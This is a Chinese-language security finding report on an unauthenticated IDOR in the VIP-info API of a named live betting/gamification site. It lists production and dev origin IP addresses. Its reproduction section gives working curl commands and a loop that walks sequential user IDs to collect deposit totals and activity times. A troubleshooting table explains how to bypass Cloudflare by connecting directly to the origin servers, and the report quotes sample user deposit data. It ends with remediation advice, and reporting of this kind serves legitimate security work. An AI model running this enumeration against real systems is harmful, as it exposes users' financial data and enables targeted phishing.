# GET /api/v1/user/vip/info/?userId= 零鉴权 IDOR：按自增 ID 遍历全站用户充值额与活跃画像

实例：https://gamification.betterwin.com（生产源站 107.22.132.37）
       https://dev-gamification.betterwin.com（源站 44.217.139.147 / 54.235.157.88 / 3.226.232.19 / 3.92.41.81）
来源：task#239 / finding_id=3350（verified / confirmed / high）

## 1. 形态

- `GET /api/v1/user/vip/info/` （不带 userId）→ 200，`userId:null`、`userStats:null`，只回 8 档公共 VIP 表（基线，4581B）
- `GET /api/v1/user/vip/info/?userId=159813` → 200，返回**该用户**的 VIP 档位 + 充值统计（4594B）
- **无 Authorization、无 Cookie、无任何凭据**

响应结构（生产）：
```json
{"data":{"message":"User VIP tier information retrieved successfully","data":{
  "userId":159813,
  "currentTier":{"vipTierId":1,"name":"Simba","level":1,...},
  "nextTier":{...},
  "userStats":{"totalDeposited":"...","depositCount":...,"registeredAt":"...","lastActiveAt":"..."},
  "allTiers":[8 档]}}}
```
dev 环境同端点更直白地回明文金额：
```json
"userStats":{"totalDeposited":"63720.37195227","depositCount":6,
 "currentMonthDeposits":0,"registeredAt":"2026-06-04T09:06:49.393Z",
 "lastActiveAt":"2026-06-04T11:08:30.137Z"}
```

## 2. 复现

```bash
H='gamification.<domain>'; SRC='<origin_ip>'; UA='Mozilla/5.0 ... Chrome/131'

# ① 基线（不带 userId）：只应看到公共档位表
curl -sk --noproxy '*' -A "$UA" --resolve "$H:443:$SRC" "https://$H/api/v1/user/vip/info/"

# ② 指定 userId（判据：userId/currentTier/userStats 全部非 null）
curl -sk --noproxy '*' -A "$UA" --resolve "$H:443:$SRC" "https://$H/api/v1/user/vip/info/?userId=159813"

# ③ 遍历（间隔 ≥3s）
for u in 100 101 500 777 1000 3000 5000 8000 12000 15000 18000 20000 22000; do
  printf '%-7s ' "$u"; curl -sk --noproxy '*' -A "$UA" --resolve "$H:443:$SRC" \
    "https://$H/api/v1/user/vip/info/?userId=$u" -o r_$u.json -w '%{http_code} %{size_download}\n'
  python3 -c "import json;d=json.load(open('r_$u.json'))['data']['data'];print('   ',d.get('userId'),(d.get('userStats') or {}).get('registeredAt'))" 2>/dev/null
  sleep 3
done
```

实测：13 个 userId 全部 200 / 5886~5887B，`registeredAt` 各不相同
（100→2026-02-10T11:44:09.745Z，500→2026-04-02T08:06:53.903Z，22000→2026-08-11T07:05:13.273Z）；
`userId=200` 返回 "User profile not found"（用户表空洞，进一步证明是真查表）。

## 3. 判据（三条缺一不可）

1. **不带 userId** → `userId:null` / `userStats:null`（默认不返回用户数据）
2. **带 userId** → 该用户专属 `currentTier` / `nextTier` / `userStats`（二分清晰）
3. **不同 userId 返回不同 `registeredAt` / `totalDeposited`**（排除静态回显/缓存）
4. 同服务其它端点无 Authorization → 401（`{"success":false,"message":"Authorization header missing or invalid format"}`，76B）
   ⇒ 只有 vip/info 漏挂鉴权，不是整站无鉴权或网关兜底

## 4. 失败/降级原因

| 现象 | 原因 |
|---|---|
| 403 且是 Cloudflare 页 | 域名被 CF 拦；`--resolve` 直连源站 IP 绕过（本实例必需） |
| `userId:null` 即使传了参数 | 参数名不是 userId（看前端 bundle）或需 header/签名 |
| 全部 userId 同一时间戳 | 打到了缓存/CDN 静态副本，换源站直连 |
| 带 Authorization 反而 401 | 该端点不校验 token；dev/prod token 隔离（dev token 打生产 → "Invalid access token"） |
| 000 / TLS EOF | 走了代理，加 `--noproxy '*'` |

## 5. 影响

- 无需任何凭据按 1,2,3… 遍历全站用户：**累计充值金额、充值次数、注册时间、最后活跃时间、VIP 档位与返水比例**
- 生产 id=100~22000 区间近乎连续存在，可直接拖全表
- 用途：精准钓鱼/社工（知道谁充了多少钱）、竞争情报、定向凭据填充
- 未含密码/资金操作能力 ⇒ 定 high（不是 critical）

## 6. 修复

- 该端点必须校验登录态，且 `userId` 只能取当前会话用户（不接受客户端传参）
- 运营侧需要查他人时走独立的管理端点 + 角色校验 + 审计日志
- 金额/活跃时间属敏感 PII，返回前做字段级最小化